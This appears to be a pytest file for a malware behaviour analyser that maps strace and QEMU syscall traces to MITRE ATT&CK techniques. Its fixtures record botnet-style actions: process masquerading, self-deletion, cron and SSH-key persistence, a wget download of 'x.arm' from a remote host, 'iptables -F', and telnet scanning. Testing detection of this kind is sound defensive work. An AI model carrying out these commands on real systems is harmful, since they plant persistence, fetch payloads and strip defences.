from specimen import behavior

STRACE = """\
14    01:52:03.602561 prctl(PR_SET_NAME, "[kworker/0:1]") = 0
14    01:52:03.602583 unlink("./sample") = 0
14    01:52:03.602606 openat(AT_FDCWD, "/etc/cron.d/x", O_WRONLY|O_CREAT|O_TRUNC, 0644) = -1 EROFS (Read-only file system)
14    01:52:03.602620 openat(AT_FDCWD, "/root/.ssh/authorized_keys", O_WRONLY|O_CREAT|O_APPEND, 0600) = -1 EROFS
14    01:52:03.602651 openat(AT_FDCWD, "/proc/cpuinfo", O_RDONLY) = 3
14    01:52:03.602735 connect(3, {sa_family=AF_INET, sin_port=htons(6667), sin_addr=inet_addr("198.51.100.23")}, 16) = -1 ENETUNREACH (Network is unreachable)
14    01:52:03.602740 connect(4, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("198.51.100.24")}, 16) = -1 ENETUNREACH
15    01:52:03.603000 execve("/opt/stubs/wget", ["wget", "http://203.0.113.50/bins/x.arm", "-O", ".s"], 0x5 /* 5 vars */) = 0
16    01:52:03.603100 execve("/opt/stubs/iptables", ["iptables", "-F"], 0x5 /* 5 vars */) = 0
14    01:52:03.603200 kill(731, SIGKILL) = -1 ESRCH (No such process)
14    01:52:03.603300 ptrace(PTRACE_TRACEME) = -1 EPERM
"""

QEMU = """\
11 openat(AT_FDCWD,"/etc/cron.d/x",O_WRONLY|O_CREAT|O_LARGEFILE|O_TRUNC,0644) = -1 errno=30 (Read-only file system)
11 unlink("./sample") = 0
11 openat(AT_FDCWD,"/proc/412/cmdline",O_RDONLY) = 3
11 openat(AT_FDCWD,"/proc/413/cmdline",O_RDONLY) = 3
11 openat(AT_FDCWD,"/proc/414/cmdline",O_RDONLY) = 3
11 connect(3,0x40800d08,16) = -1 errno=101 (Network is unreachable)
"""
QEMU_HOST = """\
14    01:52:58.221790 prctl(PR_SET_NAME, "sshd") = 0
14    01:52:58.226395 connect(3, {sa_family=AF_INET, sin_port=htons(23), sin_addr=inet_addr("198.51.100.30")}, 16) = -1 ENETUNREACH
"""


def ids(result):
    return {t["id"] for t in result["techniques"]}


def test_native_trace_maps_expected_techniques():
    result = behavior.analyse(STRACE)
    assert {
        "T1036.005",
        "T1070.004",
        "T1053.003",
        "T1098.004",
        "T1082",
        "T1071",
        "T1071.001",
        "T1105",
        "T1562.004",
        "T1489",
        "T1622",
    } <= ids(result)
    assert result["renamed_to"] == ["[kworker/0:1]"]
    assert {"ip": "198.51.100.23", "port": 6667} in [{k: n[k] for k in ("ip", "port")} for n in result["network"]]
    assert result["downloads"] == ["http://203.0.113.50/bins/x.arm"]


def test_evidence_quotes_the_trace_line():
    result = behavior.analyse(STRACE)
    cron = next(t for t in result["techniques"] if t["id"] == "T1053.003")
    assert "/etc/cron.d/x" in cron["evidence"][0]


def test_qemu_trace_uses_host_side_for_sockets_and_names():
    result = behavior.analyse(QEMU, QEMU_HOST, mode="qemu-arm")
    assert {"T1053.003", "T1070.004", "T1057", "T1036.005", "T1571"} <= ids(result)
    assert result["network"][0]["ip"] == "198.51.100.30"


def test_benign_program_trace_has_no_techniques():
    benign = """\
20    10:00:00.000001 execve("/bin/ls", ["ls", "-la"], 0x1 /* 5 vars */) = 0
20    10:00:00.000002 openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
20    10:00:00.000003 openat(AT_FDCWD, "/tmp/run", O_RDONLY|O_NONBLOCK|O_CLOEXEC|O_DIRECTORY) = 3
20    10:00:00.000004 openat(AT_FDCWD, "/dev/null", O_WRONLY) = 3
20    10:00:00.000005 connect(3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0
"""
    assert behavior.analyse(benign)["techniques"] == []


def test_many_destinations_flag_scanning():
    lines = "\n".join(
        f'9 connect(3, {{sa_family=AF_INET, sin_port=htons(23), sin_addr=inet_addr("198.51.100.{i}")}}, 16) = -1 E'
        for i in range(1, 8)
    )
    assert "T1046" in ids(behavior.analyse(lines))
